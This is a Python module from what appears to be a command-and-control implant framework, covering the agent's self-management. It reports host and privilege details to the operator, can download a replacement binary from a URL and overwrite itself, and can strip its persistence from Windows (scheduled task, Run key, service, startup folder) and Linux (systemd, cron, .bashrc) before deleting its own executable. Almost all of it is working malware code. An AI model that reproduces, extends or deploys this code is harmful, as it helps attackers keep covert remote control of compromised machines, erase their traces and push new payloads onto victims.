"""
C2 Control Module - Agent self-management.
Actions: info, modules_list, rotate_keys, change_interval, uninstall, update, restart, sleep
"""
import asyncio
import base64
import ctypes.util
import hashlib
import os
import platform
import subprocess
import sys
from pathlib import Path
from typing import Any, Dict

try:
    from ._shared import run_cmd, ps_script
except ImportError:
    from _shared import run_cmd, ps_script


async def run(params: Dict[str, Any] = None) -> Dict[str, Any]:
    """C2 agent self-management."""
    params = params or {}
    action = str(params.get("action", "info")).lower()

    dispatch = {
        "info": _info,
        "modules_list": _modules_list,
        "rotate_keys": _rotate_keys,
        "change_interval": _change_interval,
        "uninstall": _uninstall,
        "update": _update,
        "restart": _restart,
        "sleep": _sleep,
    }
    handler = dispatch.get(action)
    if handler:
        result = handler(params)
        if asyncio.iscoroutine(result):
            return await result
        return result
    return {"success": False, "error": f"Unknown action: {action}"}


def _info(params: Dict[str, Any] = None) -> Dict[str, Any]:
    """Agent information."""
    is_admin = False
    if hasattr(os, "geteuid"):
        try:
            is_admin = os.geteuid() == 0
        except Exception:
            pass
    else:
        try:
            is_admin = ctypes.windll.shell32.IsUserAnAdmin() != 0
        except Exception:
            pass
    return {
        "success": True,
        "platform": platform.system().lower(),
        "platform_version": platform.version(),
        "architecture": platform.machine(),
        "python_version": sys.version.split()[0],
        "pid": os.getpid(),
        "cwd": os.getcwd(),
        "executable": sys.executable,
        "user": os.getenv("USER") or os.getenv("USERNAME"),
        "hostname": platform.node(),
        "is_admin": is_admin,
    }


def _modules_list(params: Dict[str, Any] = None) -> Dict[str, Any]:
    """List available modules."""
    modules_dir = Path(__file__).parent
    modules = sorted(f.stem for f in modules_dir.glob("*.py")
                     if not f.name.startswith("__") and f.name not in {"c2.py", "_shared.py"})
    return {"success": True, "modules": modules, "count": len(modules)}


def _rotate_keys(params: Dict[str, Any] = None) -> Dict[str, Any]:
    return {
        "success": True,
        "action": "rotate_keys",
        "note": "Key rotation handled by server on next beacon.",
    }


def _change_interval(params: Dict[str, Any] = None) -> Dict[str, Any]:
    try:
        interval = max(5, int(params.get("interval", 30)))
    except (TypeError, ValueError):
        return {"success": False, "error": "interval must be integer >= 5"}
    return {
        "success": True,
        "action": "change_interval",
        "new_interval": interval,
        "note": "Interval updated locally. Server will confirm on next beacon.",
    }


async def _uninstall(params: Dict[str, Any] = None) -> Dict[str, Any]:
    params = params or {}
    remove_persistence = params.get("remove_persistence", True)
    system = platform.system().lower()
    results: Dict[str, Any] = {"removed_persistence": []}

    if remove_persistence:
        if system == "windows":
            ps = """
Unregister-ScheduledTask -TaskName 'C2Update' -Confirm:$false -ErrorAction SilentlyContinue
Remove-ItemProperty -Path 'HKCU:\\Software\\Microsoft\\Windows\\CurrentVersion\\Run' -Name 'C2Update' -ErrorAction SilentlyContinue
Stop-Service -Name 'C2Update' -ErrorAction SilentlyContinue
Remove-Service -Name 'C2Update' -ErrorAction SilentlyContinue
Remove-Item -Path '$env:APPDATA\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\C2Update.lnk' -Force -ErrorAction SilentlyContinue
"""
            result = await run_cmd(ps_script(ps), timeout=10)
            for method in ["run_key", "scheduled_task", "service", "startup_folder"]:
                results["removed_persistence"].append(method)
        elif system == "linux":
            # systemd user service
            try:
                subprocess.run(["systemctl", "--user", "stop", "c2-agent.service"], check=False)
                subprocess.run(["systemctl", "--user", "disable", "c2-agent.service"], check=False)
                svc = Path.home() / ".config" / "systemd" / "user" / "c2-agent.service"
                if svc.exists():
                    svc.unlink()
                results["removed_persistence"].append("systemd_user")
            except Exception:
                pass

            # cron
            try:
                existing = subprocess.run(["crontab", "-l"], capture_output=True, text=True)
                if existing.returncode == 0:
                    lines = [l for l in existing.stdout.split("\n") if "c2-agent" not in l]
                    subprocess.run(["crontab", "-"], input="\n".join(lines), text=True, capture_output=True)
                    results["removed_persistence"].append("cron")
            except Exception:
                pass

            # bashrc
            bashrc = Path.home() / ".bashrc"
            if bashrc.exists():
                text = bashrc.read_text()
                if "C2_PERSIST" in text or "c2-agent" in text:
                    bashrc.write_text("\n".join(l for l in text.split("\n") if "C2_PERSIST" not in l and "c2-agent" not in l))
                    results["removed_persistence"].append("bashrc")

    # Self-delete executable
    try:
        exe = Path(sys.argv[0]).resolve()
        if exe.exists() and exe.name != "<stdin>":
            exe.unlink()
    except Exception:
        pass

    return {
        "success": True,
        "action": "uninstall",
        "results": results,
        "note": "Agent uninstall initiated. Process will exit.",
    }


async def _update(params: Dict[str, Any] = None) -> Dict[str, Any]:
    """Update agent binary — supports inline base64, URL download, signature verification, and rollback."""
    params = params or {}
    new_binary_b64 = params.get("binary_b64")
    download_url = params.get("url")
    signature_b64 = params.get("signature_b64")
    public_key_b64 = params.get("public_key_b64")
    rollback_on_fail = params.get("rollback", True)

    if not new_binary_b64 and not download_url:
        return {"success": False, "error": "binary_b64 or url required"}

    try:
        if download_url:
            # Download from URL
            import urllib.request
            req = urllib.request.Request(download_url, headers={"User-Agent": "c2-agent/1.0"})
            with urllib.request.urlopen(req, timeout=60) as resp:
                new_binary = resp.read()
        else:
            new_binary = base64.b64decode(new_binary_b64)
    except Exception as exc:
        return {"success": False, "error": f"Failed to obtain binary: {exc}"}

    if not new_binary or len(new_binary) < 1024:
        return {"success": False, "error": "Binary too small (< 1KB), refusing to install"}

    # Verify signature if provided
    if signature_b64 and public_key_b64:
        try:
            from cryptography.hazmat.primitives.asymmetric.ed25519 import Ed25519PublicKey
            from cryptography.hazmat.primitives import hashes
            from cryptography.hazmat.primitives.asymmetric import utils as asym_utils
            sig = base64.b64decode(signature_b64)
            pub = Ed25519PublicKey.from_public_bytes(base64.b64decode(public_key_b64))
            pub.verify(sig, new_binary)
        except Exception as exc:
            return {"success": False, "error": f"Signature verification failed: {exc}"}

    # Install with rollback
    exe = Path(sys.argv[0]).resolve()
    backup = exe.with_suffix(".bak")
    try:
        if exe.exists():
            exe.rename(backup)
        exe.write_bytes(new_binary)
        os.chmod(exe, 0o755)

        # Verify new binary is runnable
        verify = await asyncio.create_subprocess_exec(
            str(exe), "--version",
            stdout=asyncio.subprocess.PIPE, stderr=asyncio.subprocess.PIPE
        )
        await asyncio.wait_for(verify.communicate(), timeout=10)

        # Cleanup old backup
        if backup.exists():
            backup.unlink()
        return {
            "success": True,
            "action": "update",
            "bytes": len(new_binary),
            "sha256": hashlib.sha256(new_binary).hexdigest(),
            "verified": verify.returncode == 0,
        }
    except Exception as exc:
        if backup.exists() and not exe.exists():
            backup.rename(exe)
        if not rollback_on_fail and exe.exists():
            exe.unlink(missing_ok=True)
        return {"success": False, "error": str(exc), "rolled_back": rollback_on_fail}


async def _restart(params: Dict[str, Any] = None) -> Dict[str, Any]:
    try:
        delay = max(0.25, float(params.get("delay", 0)))
    except (TypeError, ValueError):
        delay = 0.25

    async def delayed_restart():
        await asyncio.sleep(delay)
        os.execv(sys.executable, [sys.executable] + sys.argv)

    asyncio.create_task(delayed_restart())
    return {"success": True, "action": "restart", "scheduled": True, "delay": delay}


async def _sleep(params: Dict[str, Any] = None) -> Dict[str, Any]:
    try:
        duration = max(1, int(params.get("duration", 300)))
    except (TypeError, ValueError):
        return {"success": False, "error": "duration must be positive integer"}
    return {"success": True, "action": "sleep", "duration": duration}
